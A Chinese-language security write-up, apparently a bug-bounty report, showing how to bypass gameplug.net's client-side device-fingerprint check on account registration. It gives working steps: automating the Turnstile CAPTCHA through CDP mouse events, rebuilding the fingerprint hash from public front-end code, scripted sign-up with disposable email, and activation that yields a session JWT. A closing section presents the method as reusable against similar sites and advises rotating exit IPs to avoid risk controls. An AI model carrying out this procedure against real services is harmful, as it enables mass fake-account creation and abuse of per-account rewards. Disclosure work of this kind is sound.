# gameplug.net 注册接口 X-Device-Fp 设备闸纯客户端校验绕过

## 结论

`POST /api/auth/register/` 的「Registration is not available for this device」（403 | 88B）闸门，只校验客户端自报的
`X-Device-Fp` 请求头。该值的计算算法完全由公开前端 chunk 提供（chunk 5607 / 模块 92507），无任何服务端签发的
不可伪造量；计算结果还会被缓存进 `localStorage['gp_fp_v1']` 供后续复用。

因此「按设备限制注册」在效果上等于不存在：任何能执行页面 JS 的环境（含无头 Chromium）都能零成本产出合法 fp，
以一次性邮箱无限注册并激活 store 账号。

## 前置条件

1. 一个可读信的邮箱地址（一次性邮箱即可，本例用一次性邮箱服务生成）。
2. 一个能执行页面 JS 的浏览器（headed / 无头 Chromium 均可），要求：
   - 能加载 `challenges.cloudflare.com`（Turnstile sitekey 见下）；
   - 能对 Turnstile checkbox 发真实鼠标事件（本例用 CDP `Input.dispatchMouseEvent`）。
3. **所有注册请求必须由页面内同源 `fetch` 发出**（`credentials:'include'`）。
   直接用 curl 手填 fp 一律 403 | 88B —— 这一点本身也是判据。

## 步骤

### 0) 打开真实注册路由

```
Page.navigate https://gameplug.net/auth/signup/
```

判据：`document.readyState === 'complete'`，`window.turnstile` 可用，
表单 inputs = `[email(type=email), :password, :password, cf-turnstile-response(hidden)]`。

注意：`/auth/register/`、`/register/` 是站内 404 路由，真实注册页是 `/auth/signup/`。

### 1) 现场过 Turnstile

页面内：

```js
turnstile.render({ sitekey: '0x4AAAAAACWJF3T0L5reCAbb' })
```

随后需要穿透 closed shadow OOPIF，对 checkbox 发真实鼠标事件：

```
Input.dispatchMouseEvent(mousePressed,  x, y)
Input.dispatchMouseEvent(mouseReleased, x, y)
```

判据：`window.turnstile.getResponse()` 返回 token（本例约 730 字符，一次性）。

### 2) 复刻指纹算法并缓存

从 chunk 5607 模块 92507 读出算法，等价伪代码（各项均取浏览器可测值）：

```
fp = sha256_hex(
    navigator.platform
  + navigator.userAgent
  + navigator.languages.join(',')
  + navigator.hardwareConcurrency
  + navigator.deviceMemory
  + `${screen.width}x${screen.height}x${screen.colorDepth}@${window.devicePixelRatio}`
  + Intl.DateTimeFormat().resolvedOptions().timeZone
  + new Date().getTimezoneOffset()
  + navigator.maxTouchPoints
  + webglVendor + '|' + webglRenderer        // WEBGL_debug_renderer_info
  + canvas 指纹尾 64 字符                     // toDataURL 取后 64 位
  + 字体列表                                   // 与页面一致的检测顺序
)

localStorage['gp_fp_v1'] = fp               // 页面自身也这么缓存
```

结果是一个 64 位十六进制串（SHA-256）。

### 3) 页面内提交注册

```js
fetch('/api/auth/register/', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-Device-Fp': fp
  },
  credentials: 'include',
  body: JSON.stringify({
    email: '<一次性邮箱>',
    first_name: 'Wei',
    last_name: 'Lao',
    password: '<REDACTED>',
    password2: '<REDACTED>',
    terms_accepted: true,
    turnstile_token: token
  })
})
```

判据（成功）：

```
201 | ~123B
{"message":"Registration successful! Please check your email to verify your account.","email":"<一次性邮箱>"}
```

失败特征：

```
403 | 88B  {"error":"Registration is not available for this device"}   -> fp 不是页面内真实算出来的 / 请求不是同源发出的
400 | 47B  {"error":"Request body must be a JSON object."}             -> body 被二次 stringify（字段类型校验，非设备闸）
```

### 4) 激活并取得会话

邮件主题形如 `Welcome to <站点名> - Verify Your Email`，正文中带激活 UUID。

```
GET  /api/auth/activate/<uuid>/
  -> 200 | ~165B {"email":"...","already_active":false,"username":"<服务端预生成的随机名>"}

POST /api/auth/activate/<uuid>/
  body {"first_name":"Wei","last_name":"Lao","username":"<自定义用户名>"}
  -> 200 | ~492B {"message":"Account activated successfully!","access":"eyJ...","user_id":"<id>"}
```

`access` 为 store realm JWT，claims 形如 `{user_id:"<id>", realm:"store"}`。

### 5) 验证会话真实有效（阳性对照）

```
GET /api/auth/profile/   Authorization: Bearer <access>
  -> 200 | ~623B {"id":<id>,"is_active":true,"is_email_verified":true,"is_staff":false,"order_count":0}
```

## 判据总结（为什么算「绕过」而不是「正常注册」）

| 变量 | 结果 |
|---|---|
| curl 手填 X-Device-Fp（浏览器内取值 / 多出口 IP / 带 gp_did） | 403 | 88B「not available for this device」 |
| 页面内按公开 chunk 算法算出 fp + 同源 fetch | 201，账号创建成功 |

同一接口、同一目标、唯一变量是「fp 是否由页面内公开算法算出」，因此该闸判的就是客户端自报值，
不存在服务端可验证的硬件/密钥维度 —— 反自动化控制失效。

## 影响边界（如实，勿夸大）

成立：可零成本、可编排地量产并激活账号（本例 user_id=319，is_staff=false），为「按账号发放」的业务逻辑
（推荐奖励、优惠券/积分、试用额度等）提供无限账号供给。

不成立：新账号名下

```
GET /api/orders/orders/        -> 200 {"count":0,"results":[]}
GET /api/chat/tickets/         -> 200 {"tickets":[]}
GET /api/sellers/portal/me/    -> 200 {"has_seller":false,"sellers":[]}
```

全空，未取得任何 card code / serial / redeem_url / 他人订单号，本条**不构成**数据读取或发卡，也不带来权限提升。

## 复用提示

- 这是「客户端自报设备头」类闸门的通杀思路：先在页面外手填一发证明闸存在（负控），再在页面内复刻算法算出值（正控）。
- fp 算法一旦复刻正确，可脱离浏览器环境离线批量生成（但仍需 Turnstile token，故实际量产需页面内执行）。
- Turnstile token 一次性，每次注册都要重新过盾；同 IP 连续请求注意风控，必要时换出口。
- 若目标把 fp 也写进 localStorage 缓存键（本例 `gp_fp_v1`），说明它自己就预期该值可被客户端长期复用，
  是「纯客户端校验」的强信号。